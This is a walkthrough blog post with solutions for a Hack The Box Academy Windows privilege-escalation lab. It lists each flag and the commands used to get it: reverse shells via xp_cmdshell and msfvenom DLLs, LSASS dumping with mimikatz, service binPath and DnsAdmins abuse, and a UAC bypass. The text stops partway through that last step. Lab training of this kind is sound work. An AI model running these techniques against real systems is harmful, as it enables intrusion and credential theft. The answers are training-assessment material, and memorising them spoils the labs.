# HTB Labs: Part 21 - Windows Privilege Escalation - Full Solutions

source: https://3bdo-fathi.github.io/posts/htb-academy-part-21-windows-privilege-escalation/

Series navigation (top of a post). Styles live in assets/css/editorial.css 

Welcome to Part 21 of our hands-on walkthrough series covering the Hack The Box (HTB) Academy Certified Penetration Testing Specialist (CPTS) track. This series breaks down offensive tradecraft from initial enumeration to privilege escalation, network pivoting, and Active Directory exploitation, focused on underlying mechanics and practical remediation.

In this installment, we conduct an exhaustive technical deep-dive into Windows Privilege Escalation (Tier II • Medium • Offensive). We break down the underlying mechanics of local Windows privilege escalation, service misconfigurations, unquoted service paths, weak permissions, token manipulation (Potato exploits), UAC bypasses, and registry hijacks, dissect hands-on offensive vectors, analyze realistic defensive telemetry, and walk through the lab exercises step-by-step with practical methodology notes.

## Module Specifications & Target Architecture

| Attribute | Specification |

| Module Name | Windows Privilege Escalation |

| Official HTB Academy Track | https://academy.hackthebox.com/module/67 |

| Curriculum Tier & Difficulty | Tier II • Medium |

| Certification Pathway | HTB Certified Penetration Testing Specialist (CPTS) (Part 21 of 41) |

| Author & Technical Attribution | Abdulrahman M. Fathi (0x3bdo) |

| Content Focus | Hands-on Walkthrough & Remediation |

## Key Technical Takeaways

- Service Misconfiguration Abuse: Exploits unquoted service paths, insecure service binary permissions, and weak service configurations (`sc.exe config`).

- Token Privileges & Potato Exploits: Weaponizes `SeImpersonatePrivilege` and `SeAssignPrimaryToken` using RoguePotato, PrintSpoofer, and GodPotato.

- User Account Control (UAC) Bypasses: Identifies auto-elevating Windows binaries and hijacks registry keys (`hkcu\software\classes`) to bypass UAC prompts.

- DLL Hijacking: Injects malicious DLLs into search paths of elevated executables missing standard library dependencies.

- AlwaysInstallElevated & Credential Harvesting: Exploits MSI installer registry flags and extracts stored credentials from unattended installation scripts.

## Executive Summary & Assessment Scope

Gaining a low-privileged shell on a Windows system is only the starting point. Achieving complete host control requires escalating privileges to `NT AUTHORITY\SYSTEM` or local administrator by auditing host misconfigurations, service permissions, and kernel tokens.

This module provides a battle-tested roadmap for Windows local privilege escalation. We analyze automated tools (WinPEAS, Seatbelt), manually inspect service permissions, execute potato token impersonation attacks, bypass UAC controls, and secure full system control, validating every flag.

## Hands-on Lab Walkthrough & Methodology

### Windows Privilege Escalation

Lab Question (Page 1): What is the IP address of the other NIC attached to the target host?

Flag / Answer: `172.16.20.45`

#### Technical Methodology & Exploit Execution:

```
1
xfreerdp /v:<Target IP> /u:<username> /p:<password> /dynamic-resolution
```

Getting the Lay of the Land
Situational Awareness:

Lab Question: What is the IP address of the other NIC attached to the target host?

Flag / Answer: `172.16.20.45`

#### Technical Methodology & Exploit Execution:

Login to the Windows target machine, open cmd and run the
command:
ipconfig

[img: Figure 1.1 — Lab execution and output verification (Page 1)]

Lab Question (Page 2): What executable other than cmd.exe is blocked by AppLocker?

Flag / Answer: `powershell_ise.exe`

#### Technical Methodology & Exploit Execution:

we run the powershell command:

```
1
Get-AppLockerPolicy -Effective | select -ExpandProperty
```

RuleCollections

There are 2 rules with ‘Action: Deny’ – one which belongs to the cmd.exe
(which we are instructed to exclude), and the other is ‘powershell_ise.exe’.

[img: Figure 2.1 — Lab execution and output verification (Page 2)]
Figure 2.1 — Lab execution and output verification (Page 2)

### Initial Enumeration

Lab Question (Page 3): What non-default privilege does the htb-student user have?

Flag / Answer: `SeTakeOwnershipPrivilege`

#### Technical Methodology & Exploit Execution:

login to the target Windows machine, and on powershell AS
ADMINISTRATOR, run the command:

```
1
whoami /priv
```

we will get this list of privileges, we can see the privilege
‘SeTakeOwnershipPrivilege’:

The privilege allows the user to take ownership for every resource within the
machine (file, folder, registry key, etc..).
Now, Let’s run the same command from NORMAL powershell:

It’s not there.
The reason that the non-default privilege appears on administrator powershell
and not normal one, is that the administrator powershell runs with a security
token that includes additional privileges that are not present in a standard user
token – which also includes the ‘SeTakeOwnershipPrivilege’.

[img: Figure 3.1 — Lab execution and output verification (Page 3)]
Figure 3.1 — Lab execution and output verification (Page 3)

[img: Figure 3.2 — Lab execution and output verification (Page 3)]
Figure 3.2 — Lab execution and output verification (Page 3)

Lab Question (Page 4): Who is a member of the Backup Operators group?

Flag / Answer: `sarah`

#### Technical Methodology & Exploit Execution:

let’s run the powershell command:

```
1
net localgroup "Backup Operators"
```

to look for members within ‘Backup Operators’ group:

Lab Question: What service is listening on port 8080 (service name not the executable)?

Flag / Answer: `Tomcat8`

#### Technical Methodology & Exploit Execution:

We will start by looking for the connection that runs on port 8080
with the powershell command:

```
1
netstat -ano | findstr 8080
```

where netstat is a command that displays network connections. With the flags:

We are looking for the network connection running on port 8080 (hence the
‘findstr’:

We can observe that the process (service in this case) ID that operates the port
8080 is 2184.
Let’s see what service has this PID.

[img: Figure 4.1 — Lab execution and output verification (Page 4)]
Figure 4.1 — Lab execution and output verification (Page 4)

[img: Figure 4.2 — Lab execution and output verification (Page 4)]
Figure 4.2 — Lab execution and output verification (Page 4)

[img: Figure 4.3 — Lab execution and output verification (Page 4)]
Figure 4.3 — Lab execution and output verification (Page 4)

Lab Question (Page 5): What user is logged in to the target host?

Flag / Answer: `sccm_svc`

#### Technical Methodology & Exploit Execution:

we run the command (cmd or powershell, doesn’t matters):
query user

There is 1 user logged in, in addition for our own.

Lab Question: What type of session does this user have?

Flag / Answer: `console`

#### Technical Methodology & Exploit Execution:

On the same command’s output above, look one column to the right.

[img: Figure 5.1 — Lab execution and output verification (Page 5)]
Figure 5.1 — Lab execution and output verification (Page 5)

[img: Figure 5.2 — Lab execution and output verification (Page 5)]
Figure 5.2 — Lab execution and output verification (Page 5)

[img: Figure 5.3 — Lab execution and output verification (Page 5)]
Figure 5.3 — Lab execution and output verification (Page 5)

### Communication with Processes

Lab Question (Page 6): What service is listening on 0.0.0.0:21? (two words)

Flag / Answer: `FileZilla Server`

#### Technical Methodology & Exploit Execution:

we will conduct the same solution process we did in the previous
section (third question) when determining the service running on port 8080.
First, we will run the PowerShell command to get the PID of the service utilizing
the port 21 and listening on all interfaces:

```
1
netstat -ano | findstr 0.0.0.0:21
```

the PID is 1468

The next powershell command is to discover the service name from the PID:

```
1
Get-WmiObject -Query "SELECT * FROM Win32_Service WHERE ProcessId = 1468" | Select-Object -Property Name, DisplayName
```

Lab Question: Which account has WRITE_DAC privileges over the \pipe\SQLLocal\SQLEXPRESS01 named pipe?

Flag / Answer: `NT SERVICE\MSSQL$SQLEXPRESS01`

#### Technical Methodology & Exploit Execution:

We will use the tool ‘AccessChk’ (sys-internal tool provided for us
within the target machine). this tool can check which users have what rights to
what resources (in this case – pipes (a method to transfer data between
processes, in windows pipes can be named and represented as objects)).
‘WRITE_DAC’ - Write Discretionary Access Control is a right that allows the user
to modify said objects, granting them greater control on the pipe:

[img: Figure 6.1 — Lab execution and output verification (Page 6)]
Figure 6.1 — Lab execution and output verification (Page 6)

[img: Figure 6.2 — Lab execution and output verification (Page 6)]
Figure 6.2 — Lab execution and output verification (Page 6)

[img: Figure 7.1 — Lab execution and output verification (Page 7)]
Figure 7.1 — Lab execution and output verification (Page 7)

[img: Figure 7.2 — Lab execution and output verification (Page 7)]
Figure 7.2 — Lab execution and output verification (Page 7)

[img: Figure 7.3 — Lab execution and output verification (Page 7)]
Figure 7.3 — Lab execution and output verification (Page 7)

#### Technical Methodology & Exploit Execution:

accesschk.exe -accepteula -w \pipe\SQLLocal\SQLEXPRESS01 -v

We can spot the ‘WRITE_DAC’ by the arrow. And see it a right of the account
‘NT SERVICE\MSSQL$SQLEXPRESS01’, which is a service account used by SQL
Server (‘RW’ stands for READ-WRITE).

[img: Figure 8.1 — Lab execution and output verification (Page 8)]
Figure 8.1 — Lab execution and output verification (Page 8)

[img: Figure 8.2 — Lab execution and output verification (Page 8)]
Figure 8.2 — Lab execution and output verification (Page 8)

### SeImpersonate and SeAssignPrimaryToken

Lab Question (Page 9): Escalate privileges using one of the methods shown in this section. Submit the contents of the flag file located at c:\Users\Administrator\Desktop\SeImpersonate\flag.txt

Flag / Answer: `F3ar_th3_p0tato!`

#### Technical Methodology & Exploit Execution:

the first thing we will notice that the usual RDP login to the target
Windows machine with the provided credentials will fail:

We will have to find another way for login to the machine.
The sql-based credentials and the section guide of course give heavy hints for
the right method, but let’s run ‘nmap’ anyway to be sure:

```
1
nmap 10.129.43.43 -sV -p 1-7500
```

[img: Figure 9.1 — Lab execution and output verification (Page 9)]
Figure 9.1 — Lab execution and output verification (Page 9)

[img: Figure 9.2 — Lab execution and output verification (Page 9)]
Figure 9.2 — Lab execution and output verification (Page 9)

There several available other options, let’s take the one ‘implied’ by the section
guide and go to port 1433 sql connection.
Now, within the pwnbox there is a built in ‘mssqlclient’ tool, however its
malfunctioning, we will have to manually download the tool by ourself (from
the link just above), and set it up in a python virtual environment (venv) with
the necessary modules for it to work.

So, on the pwnbox, first let’s make a new directory called ‘mssqlclient1’, then run ‘ls’ to confirm directory creation:

```
1
2
3
4
5
mkdir mssqlclient1
```bash

```bash
ls | grep mssqlclient1
```

Next: download the ‘mssqlclient.py’ tool from the GitHub link above to the
created directory:

[img: Figure 10.1 — Lab execution and output verification (Page 10)]
Figure 10.1 — Lab execution and output verification (Page 10)

[img: Figure 10.2 — Lab execution and output verification (Page 10)]
Figure 10.2 — Lab execution and output verification (Page 10)

*note, to differentiate the existing built in ‘mssqlclient’ to the ‘mssqlclient’ we
just downloaded, I called it ‘mssqlclient1.py’. *
After the download, run the commands:

```
1
cd mssqlclient1
```

```
1
2
3
4
```bash

```bash
ls
```

to move to our created directory, and confirm download:

The next step, is to create python virtual environment, and install there the

```
1
python module 'impacket'.
```

We will run the sequence of commands:

```
1
python3 -m venv impacket-env
```

source impacket-env/bin/activate

```
1
pip install impacket
```

[img: Figure 11.1 — Lab execution and output verification (Page 11)]
Figure 11.1 — Lab execution and output verification (Page 11)

[img: Figure 11.2 — Lab execution and output verification (Page 11)]
Figure 11.2 — Lab execution and output verification (Page 11)

the commands will create a virtual environment in our ‘mssqlclient1’ directory,
activate it, and install the module ‘impacket’ in it.

When done, we can run the downloaded ‘mssqlclient1.py’ with
‘sql_dev:Str0ng_P@ssw0rd!’ credentials on the target Windows machine with
the  command

```
1
python3 mssqlclient1.py sql_dev@<target-IP> -windows-auth
```

we will be prompted for password. Enter the password.

And we are connected to the SQL based shell on the target machine.
To enhance shell capabilities, we will insert in it reverse shell command to
netcat listener.

So we will open a new terminal for the netcat listener on port 4444, and run
in it:

```
1
nc -lnvp 4444
```

*port 4444 was arbitrary chosen. *

[img: Figure 12.1 — Lab execution and output verification (Page 12)]
Figure 12.1 — Lab execution and output verification (Page 12)

[img: Figure 12.2 — Lab execution and output verification (Page 12)]
Figure 12.2 — Lab execution and output verification (Page 12)

Now for the reverse shell payload – we will go to https://www.revshells.com
Enter our listener (attacking pwnbox) IP and port:

*the IP can be obtained with ‘ifconfig’ command on the pwnbox machine. *
And on the payload options we select: OS - windows, and ‘PowerShell #3
(Base64)

In the screenshot we can see on the bottom right the beginning of the payload.

From the payload, we copy ONLY the base64 string (omitting the part of
‘powershell -e’):

[img: Figure 13.1 — Lab execution and output verification (Page 13)]
Figure 13.1 — Lab execution and output verification (Page 13)

[img: Figure 13.2 — Lab execution and output verification (Page 13)]
Figure 13.2 — Lab execution and output verification (Page 13)

[img: Figure 13.3 — Lab execution and output verification (Page 13)]
Figure 13.3 — Lab execution and output verification (Page 13)

[img: Figure 13.4 — Lab execution and output verification (Page 13)]
Figure 13.4 — Lab execution and output verification (Page 13)

#### Technical Methodology & Exploit Execution:

xp_cmdshell powershell -e “<base64 payload here>”
as we can see, the copied base64 payload are within quotation marks, that’s
why a we could not direct copy the ‘powershell -e’ as well.

- xp_cmdshell should be enabled by default, if it isn’t, run
‘enable_xp_cmdshell’ (no need for ‘RECONFIGURE’ as Impacket does this for
us). *

Once the command is run – we should have a reverse shell:

We have a reverse shell (a powershell one).

Now, let’s run on the reverse shell:

```
1
2
whoami
whoami /priv
```

the first command for who we are, the second command is for what privileges
we have:

[img: Figure 14.1 — Lab execution and output verification (Page 14)]
Figure 14.1 — Lab execution and output verification (Page 14)

[img: Figure 15.1 — Lab execution and output verification (Page 15)]
Figure 15.1 — Lab execution and output verification (Page 15)

[img: Figure 15.2 — Lab execution and output verification (Page 15)]
Figure 15.2 — Lab execution and output verification (Page 15)

[img: Figure 15.3 — Lab execution and output verification (Page 15)]
Figure 15.3 — Lab execution and output verification (Page 15)

#### Technical Methodology & Exploit Execution:

```
1
type c:\Users\Administrator\Desktop\SeImpersonate\flag.txt
```

[img: Figure 16.1 — Lab execution and output verification (Page 16)]
Figure 16.1 — Lab execution and output verification (Page 16)

[img: Figure 16.2 — Lab execution and output verification (Page 16)]
Figure 16.2 — Lab execution and output verification (Page 16)

[img: Figure 16.3 — Lab execution and output verification (Page 16)]
Figure 16.3 — Lab execution and output verification (Page 16)

[img: Figure 16.4 — Lab execution and output verification (Page 16)]
Figure 16.4 — Lab execution and output verification (Page 16)

### SeDebugPrivilege

Lab Question (Page 17): Leverage SeDebugPrivilege rights and obtain the NTLM password hash for the sccm_svc account.

Flag / Answer: `64f12cddaa88057e06a81b54e73b949b`

#### Technical Methodology & Exploit Execution:

First, we login with the usual RDP to the target Windows machine
with the provided credentials (in there the user is ‘jordan’.
Now, open powershell as ADMINISTRATOR and run:

```
1
whoami /priv
```

and we can see we have ‘SeDebugPrivilege’

‘SeDebugPrivilege’ is a privilege that allows the user access to other process,
including those  they do not own. This is a powershell right as it can be used to
capture sensitive information from system memory, or access/modify kernel
and application structures.

We will use the privilege to dump process memory of the process LSASS - Local
Security Authority Subsystem Service , which stores user credentials after a
user logs on to a system.

Now we will use the SysInternal tool ‘ProcDump’ located inin C:\Tools

```
1
cd C:\Tools\Procdump
```

.\procdump.exe -accepteula -ma lsass.exe lsass.dmp
The tool will dump the memory of the LSASS process to a output file

[img: Figure 17.1 — Lab execution and output verification (Page 17)]
Figure 17.1 — Lab execution and output verification (Page 17)

And we have an output file ‘lsass.dmp’:

Move the ‘lsass.dmp’ file to the folder ‘C\Tools\Mimikatz\x64':

```
1
mv .\lsass.dmp C:\Tools\Mimikatz\x64
```

```
1
cd C:\Tools\Mimikatz\x64
```

```
1
ls
```

We will use it with mimikatz:

And the mimikatz CLI is activated:

[img: Figure 18.1 — Lab execution and output verification (Page 18)]
Figure 18.1 — Lab execution and output verification (Page 18)

[img: Figure 18.2 — Lab execution and output verification (Page 18)]
Figure 18.2 — Lab execution and output verification (Page 18)

[img: Figure 18.3 — Lab execution and output verification (Page 18)]
Figure 18.3 — Lab execution and output verification (Page 18)

[img: Figure 18.4 — Lab execution and output verification (Page 18)]
Figure 18.4 — Lab execution and output verification (Page 18)

And let’s run the mimikatz commands:
log
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords
and we are presented with the start of the output:

The ‘log’ commands, output all the output to ‘mimikatz.log’ file, the
‘sekurlsa::minidump lsass.dmp; sekurlsa::logonpasswords’ commands make
sure to extract the users relevant logins data  from ‘lsass.dmp’
So, in short – the commands take the raw logins data from lsass.dmp, and
outputs the extracted data it to mimikatz.log.
Let’s open the file, and search for ‘sccm_svc’ account:

Here (red arrow) is the NTLM hash of ‘sccm_svc’.

[img: Figure 19.1 — Lab execution and output verification (Page 19)]
Figure 19.1 — Lab execution and output verification (Page 19)

[img: Figure 19.2 — Lab execution and output verification (Page 19)]
Figure 19.2 — Lab execution and output verification (Page 19)

### SeTakeOwnershipPrivilege

Lab Question (Page 20): Leverage SeTakeOwnershipPrivilege rights over the file located at “C:\TakeOwn\flag.txt” and submit the contents.

Flag / Answer: `1m_th3_f1l3_0wn3r_n0W!`

#### Technical Methodology & Exploit Execution:

First, let’s RDP login to the target windows machine.
Now, open powershell as ADMINISTRATOR and run:

```
1
whoami /priv we have 'SeTakeOwnershipPrivilege'
```

Meaning this right can grant ownership to the user to any object within the
machine.
However as we can notice – the privilege is disables.
Let’s enable it with the tool ‘Enable-Privilege.ps1’ – we will find it in C:\Tools:

```
1
2
cd C:\Tools
Import-Module .\Enable-Privilege.ps1 .\EnableAllTokenPrivs.ps1
```

Then we run again

```
1
whoami /priv
```

to confirm the privilege is enabled.

Ok good the privilege is enabled.

[img: Figure 20.1 — Lab execution and output verification (Page 20)]
Figure 20.1 — Lab execution and output verification (Page 20)

[img: Figure 20.2 — Lab execution and output verification (Page 20)]
Figure 20.2 — Lab execution and output verification (Page 20)

#### Technical Methodology & Exploit Execution:

```
1
Get-ChildItem -Path 'C:\TakeOwn\flag.txt' | Select Fullname,LastWriteTime,Attributes,@{Name="Owner";Expression= { (Get-Acl $_.FullName).Owner }}
```

There is some information, but the owner value is missing (probably due to lack
of permission). Let’s try to get some information on the parent folder, we will use the command:

```
1
2
cmd /c dir /q 'C:\TakeOwn'
(run cmd from powershell, and with '\q' – look for the folder owners
```

The owner of the directory is ‘sccm_svc’.

We will change ownership of the file with the command:
takeown /f ‘C:\TakeOwn\flag.txt’
‘/f’ stands for the target file or folder to take ownership.

Let’s run again

```
1
Get-ChildItem -Path 'C:\TakeOwn\flag.txt' | Select Fullname,LastWriteTime,Attributes,@{Name="Owner";Expression= { (Get-Acl $_.FullName).Owner }}to confirm the folder ownership
```

change
To confirm change of file’s ownership

[img: Figure 21.1 — Lab execution and output verification (Page 21)]
Figure 21.1 — Lab execution and output verification (Page 21)

[img: Figure 21.2 — Lab execution and output verification (Page 21)]
Figure 21.2 — Lab execution and output verification (Page 21)

[img: Figure 21.3 — Lab execution and output verification (Page 21)]
Figure 21.3 — Lab execution and output verification (Page 21)

#### Technical Methodology & Exploit Execution:

```
1
icacls 'C:\TakeOwn\flag.txt' /grant htb-student:R
```

now our user should have reading permissions to the file:

*We can replace R with F if we want to grant full permissions. Further info can
be found here. *

Now we can run

```
1
cat C:\TakeOwn\flag.txt
```

to get the flag:

We can also use the GUI as well:

[img: Figure 22.1 — Lab execution and output verification (Page 22)]
Figure 22.1 — Lab execution and output verification (Page 22)

[img: Figure 22.2 — Lab execution and output verification (Page 22)]
Figure 22.2 — Lab execution and output verification (Page 22)

[img: Figure 22.3 — Lab execution and output verification (Page 22)]
Figure 22.3 — Lab execution and output verification (Page 22)

[img: Figure 22.4 — Lab execution and output verification (Page 22)]
Figure 22.4 — Lab execution and output verification (Page 22)

[img: Figure 22.5 — Lab execution and output verification (Page 22)]
Figure 22.5 — Lab execution and output verification (Page 22)

### Windows Built-in Groups

Lab Question (Page 23): Leverage SeBackupPrivilege rights and obtain the flag located at c:\Users\Administrator\Desktop\SeBackupPrivilege\flag.txt

Flag / Answer: `Car3ful_w1th_gr0up_m3mberSh1p!`

#### Technical Methodology & Exploit Execution:

connect with RDP to the windows target machine.
Now for this category let’s learn a new command:

```
1
whoami /groups
```

the command displays the groups our user is member of:

We will notice that the user belongs to the group ‘Backup Operators’.
Membership in this group grants its users the privileges of ‘SeBackupPrivilege’
and ‘SeRestorePrivilege’. We will use the tool ‘SeBackupPrivilege’ to exploit
them to obtain privilege escalation. in the target machine it is built in ‘C:\Tools’:

Let’s run the commands

```
1
2
3
cd C:\Tools
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

To import the modules

[img: Figure 23.1 — Lab execution and output verification (Page 23)]
Figure 23.1 — Lab execution and output verification (Page 23)

[img: Figure 23.2 — Lab execution and output verification (Page 23)]
Figure 23.2 — Lab execution and output verification (Page 23)

[img: Figure 23.3 — Lab execution and output verification (Page 23)]
Figure 23.3 — Lab execution and output verification (Page 23)

#### Technical Methodology & Exploit Execution:

Copy-FileSeBackupPrivilege
‘c:\Users\Administrator\Desktop\SeBackupPrivilege\flag.txt’
‘c:\Users\svc_backup\Desktop\flag.txt’

[img: Figure 24.1 — Lab execution and output verification (Page 24)]
Figure 24.1 — Lab execution and output verification (Page 24)

[img: Figure 24.2 — Lab execution and output verification (Page 24)]
Figure 24.2 — Lab execution and output verification (Page 24)

[img: Figure 24.3 — Lab execution and output verification (Page 24)]
Figure 24.3 — Lab execution and output verification (Page 24)

And here is the flag in our desktop:

Let’s open it:

[img: Figure 25.1 — Lab execution and output verification (Page 25)]
Figure 25.1 — Lab execution and output verification (Page 25)

[img: Figure 25.2 — Lab execution and output verification (Page 25)]
Figure 25.2 — Lab execution and output verification (Page 25)

### Event Log Readers

Lab Question (Page 26): Using the methods demonstrated in this section find the password for the user mary.

Flag / Answer: `W1ntergreen_gum_2021!`

#### Technical Methodology & Exploit Execution:

let’s RDP login to the windows target machine with the provided
credentials.
Then, we will run the powershell command:
wevtutil qe Security /rd:true /f:text | Select-String
“/user”
the command queries the Security event logs (within Windows Event Viewer),
in reverse chronological order (‘/rd:true’), in text format (‘/f:text’), and filter for
strings which contain ‘user’, the purpose of the command is to detect user
activities within the system:

Another other results – we will find mary’s – she authenticated for a resource
(the folder ‘DB01\scripts’) within the share Z.

[img: Figure 26.1 — Lab execution and output verification (Page 26)]
Figure 26.1 — Lab execution and output verification (Page 26)

### DnsAdmins

Lab Question (Page 27): Leverage membership in the DnsAdmins group to escalate privileges. Submit the contents of the flag located at c:\Users\Administrator\Desktop\DnsAdmins\flag.txt

Flag / Answer: `Dll_abus3_ftw!`

#### Technical Methodology & Exploit Execution:

First, let’s RDP login to the target Windows machine with the provided
credentials.
Now, let’s run

```
1
whoami /groups
```

to see what groups our user is member of:

We take note on the ‘DnsAdmins’ group. Members of the group can access to
DNS information within the network. The DNS service is running on ‘SYSTEM’
privileges, so we can use that to escalate our own.
For that let’s go to the pwnbox (linux - (IP 10.10.15.166)) and use it to generate
malicious DLL payload to add our user ‘netadm’ to ‘domain admins’ group. We
will use the tool ‘msfvenom’ for that, and run the command:

```
1
msfvenom -p windows/x64/exec cmd='net group "domain admins"
```

netadm /add /domain’ -f dll -o adduser.dll

[img: Figure 27.1 — Lab execution and output verification (Page 27)]
Figure 27.1 — Lab execution and output verification (Page 27)

[img: Figure 27.2 — Lab execution and output verification (Page 27)]
Figure 27.2 — Lab execution and output verification (Page 27)

#### Technical Methodology & Exploit Execution:

dnscmd.exe /config /serverlevelplugindll
C:\Users\netadm\adduser.dll

For the dll to be loaded to the dns service, we need to restart the service.

We will have to confirm out user has the permissions to do that - First we need
the users sid (‘netadm’ In our case), we will use the command

```
1
cmd /c 'wmic useraccount where name="netadm" get sid'
```

*‘cmd /c’ is for executing cmd command with powershell. *

[img: Figure 28.1 — Lab execution and output verification (Page 28)]
Figure 28.1 — Lab execution and output verification (Page 28)

[img: Figure 28.2 — Lab execution and output verification (Page 28)]
Figure 28.2 — Lab execution and output verification (Page 28)

[img: Figure 28.3 — Lab execution and output verification (Page 28)]
Figure 28.3 — Lab execution and output verification (Page 28)

#### Technical Methodology & Exploit Execution:

```
1
sc.exe sdshow DNS
```

The keyword is ‘RPWP’ which means we have RP=service start permissions, and
WP=service stop permissions. For further reading.

Good – we can restart the service, let’s restart it:

```
1
2
cmd /c 'sc stop dns'
cmd /c 'sc start dns'
```

Now  let’s confirm our user was added to ‘domain admins’ group:

```
1
net group "Domain Admins" /dom
```

[img: Figure 29.1 — Lab execution and output verification (Page 29)]
Figure 29.1 — Lab execution and output verification (Page 29)

[img: Figure 29.2 — Lab execution and output verification (Page 29)]
Figure 29.2 — Lab execution and output verification (Page 29)

#### Technical Methodology & Exploit Execution:

shutdown /l
the command will kick us off from the RDP , run the ‘xfreerdp’ command again and login.
When done – we will have access to the flag within admin folder:

[img: Figure 30.1 — Lab execution and output verification (Page 30)]
Figure 30.1 — Lab execution and output verification (Page 30)

[img: Figure 30.2 — Lab execution and output verification (Page 30)]
Figure 30.2 — Lab execution and output verification (Page 30)

### Print Operators

Lab Question (Page 31): Follow the steps in this section to escalate privileges to SYSTEM, and submit the contents of the flag.txt file on administrator’s Desktop. Necessary tools for both methods can be found in the C:\Tools directory, or you can practice compiling and uploading them on your own.

Flag / Answer: `Pr1nt_0p3rat0rs_ftw!`

#### Technical Methodology & Exploit Execution:

First, we RDP login to the windows target machine.
Then, on ADMINISTRATOR powershell - let’s run:

```
1
whoami /priv
```

to check our privileges:

We have the privilege ‘SeLoadDriverPrivilege’ – a privilege that allows us to
modify printers connected to a Domain Controller, as well as the ability to log
on locally to a Domain Controller and shut it down.
However, currently its disabled.
Let’s cd our way to tools, and see what we have:

```
1
cd C:\Tools
```

```
1
ls
```

we have several tools available for us in the target machine.

[img: Figure 31.1 — Lab execution and output verification (Page 31)]
Figure 31.1 — Lab execution and output verification (Page 31)

[img: Figure 31.2 — Lab execution and output verification (Page 31)]
Figure 31.2 — Lab execution and output verification (Page 31)

We can see we have in out disposal ‘EnableSeLoadDriverPrivilege’ executable
tool, let’s run it:
.\EnableSeLoadDriverPrivilege.exe

We see our necessary privilege had enabled.
Now, we will run ExploitCapcom:
.\ExploitCapcom\ExploitCapcom.exe
When running -  A system cmd-shell will spawned, let’s run whoami in it:

```
1
whoami
```

We are system.
Let’s run:

```
1
type C:\Users\Administrator\Desktop\flag.txt > output.txt
```

*The output redirection is essential because in the system-cmd terminal you
can’t mark text for copy. *
The execution will create a file called ‘output.txt’ on where we run it (in this
case its ‘C:\Tools’) – that file will contain the command output – the flag, let’s
open the file:

*NOTE – the section mentioned an additional step of adding a reference to the
drive within the registry editor, but in this task, it was not essential for task
completion therefore it was not included. For further info – go to the section
guide in the link at the begging of the writeup. *

[img: Figure 32.1 — Lab execution and output verification (Page 32)]
Figure 32.1 — Lab execution and output verification (Page 32)

[img: Figure 32.2 — Lab execution and output verification (Page 32)]
Figure 32.2 — Lab execution and output verification (Page 32)

[img: Figure 32.3 — Lab execution and output verification (Page 32)]
Figure 32.3 — Lab execution and output verification (Page 32)

### Server Operators

Lab Question (Page 33): Escalate privileges using the methods shown in this section and submit the contents of the flag located at c:\Users\Administrator\Desktop\ServerOperators\flag.txt

Flag / Answer: `S3rver_0perators_@ll_p0werfull!`

#### Technical Methodology & Exploit Execution:

First, we RDP login to the windows target machine.
Then – let’s check our group with the cmd (also powershell can be used,but this
time we will use cmd):

```
1
whoami /groups
```

The group relevant for us in this case is ‘Server Operators’

Then, we run the cmd command:

```
1
sc qc AppReadiness
```

to query the ‘app-readiness’ service for information:

The service starts as SYSTEM.

[img: Figure 33.1 — Lab execution and output verification (Page 33)]
Figure 33.1 — Lab execution and output verification (Page 33)

[img: Figure 33.2 — Lab execution and output verification (Page 33)]
Figure 33.2 — Lab execution and output verification (Page 33)

#### Technical Methodology & Exploit Execution:

```
1
net localgroup Administrators
```

[img: Figure 34.1 — Lab execution and output verification (Page 34)]
Figure 34.1 — Lab execution and output verification (Page 34)

[img: Figure 34.2 — Lab execution and output verification (Page 34)]
Figure 34.2 — Lab execution and output verification (Page 34)

#### Technical Methodology & Exploit Execution:

```
1
sc config AppReadiness binPath= "cmd /c net localgroup Administrators server_adm /add"
```

‘server_adm’ is our username. The command is expected to take a path to
executable, but here it takes the cmd command ‘net localgroup Administrators
server_adm /add’ on the executable path to run.
*AppReadiness is a services whose task is to execute certain application at
certain conditions (start up, user logon, ect..). *
So in our case the service is taking our user-adding to Administrarors group
cmd command instead of path to executable:

Now let’s start the service:

Now – the service start up had failed (because its input is not a path), BUT - our
cmd command was executed, to confirm - let’s check

```
1
net localgroup Administrators
```

again:

[img: Figure 35.1 — Lab execution and output verification (Page 35)]
Figure 35.1 — Lab execution and output verification (Page 35)

[img: Figure 35.2 — Lab execution and output verification (Page 35)]
Figure 35.2 — Lab execution and output verification (Page 35)

[img: Figure 35.3 — Lab execution and output verification (Page 35)]
Figure 35.3 — Lab execution and output verification (Page 35)

#### Technical Methodology & Exploit Execution:

shutdown /l
and RDP login again – when re-logged in, the administrative privileges of our
user will take place, and we can get our way to the flag:

[img: Figure 36.1 — Lab execution and output verification (Page 36)]
Figure 36.1 — Lab execution and output verification (Page 36)

[img: Figure 36.2 — Lab execution and output verification (Page 36)]
Figure 36.2 — Lab execution and output verification (Page 36)

### User Account Control

Lab Question (Page 37): Follow the steps in this section to obtain a reverse shell connection with normal user privileges and another which bypasses UAC. Submit the contents of flag.txt on the sarah user’s Desktop when finished.

Flag / Answer: `I_bypass3d_Uac!`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to our target windows machine, with the
provided credentials.
We will use reverse shell to get the flag from the user’s desktop.
There are several approaches it can be done, we will use the approach depicted
by the section.
We will begin in the linux attacker pwnbox – we will use ‘msfvenom’ to create a
malicious dll with the command:

```
1
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.15.241 LPORT=4444 -f dll > srrstr.dll
```

*the payload will initiate reverse shell to attacker in the IP ‘10.10.15.241’ and
port 4444. *
When done, we will confirm payload creation with ‘ls’:

Now let’s transfer the created payload to the target machine, via python temp
server  - let’s initialize on the pwnbox the server:

```
1
python -m http.server 8080
```

[img: Figure 37.1 — Lab execution and output verification (Page 37)]
Figure 37.1 — Lab execution and output verification (Page 37)

[img: Figure 37.2 — Lab execution and output verification (Page 37)]
Figure 37.2 — Lab execution and output verification (Page 37)

and on the target machine – on the path ‘C:\Users\sarah\Documents’ (‘sarah’
is our username), we will download the dll payload:

```
1
iwr -uri http://10.10.15.241:8080/srrstr.dll -outfile
```

srrstr.dll

Now that the malicious payload dll is on the target machine, let’s explain a bit
how it is executed to initiate a reverse shell, first – running:
[environment]::OSVersion.Version
Will give us the machine OS version:

The build is ‘14393’, now – we are going to use this UACME project of UAC
(User Access Control) bypass which works on said build - This technique targets
the 32-bit version of the auto-elevating binary SystemPropertiesAdvanced.exe.
There are many trusted binaries that Windows will allow to auto-elevate
without the need for a UAC consent prompt. The
‘SystemPropertiesAdvanced.exe’ executable will load the ‘srrstr.dll’, which
serves our malicious reverse shell payload.
The ‘SystemPropertiesAdvanced.exe’ will look for the dll, among other places,
in any path found within

```
1
cmd /c echo %PATH%
```

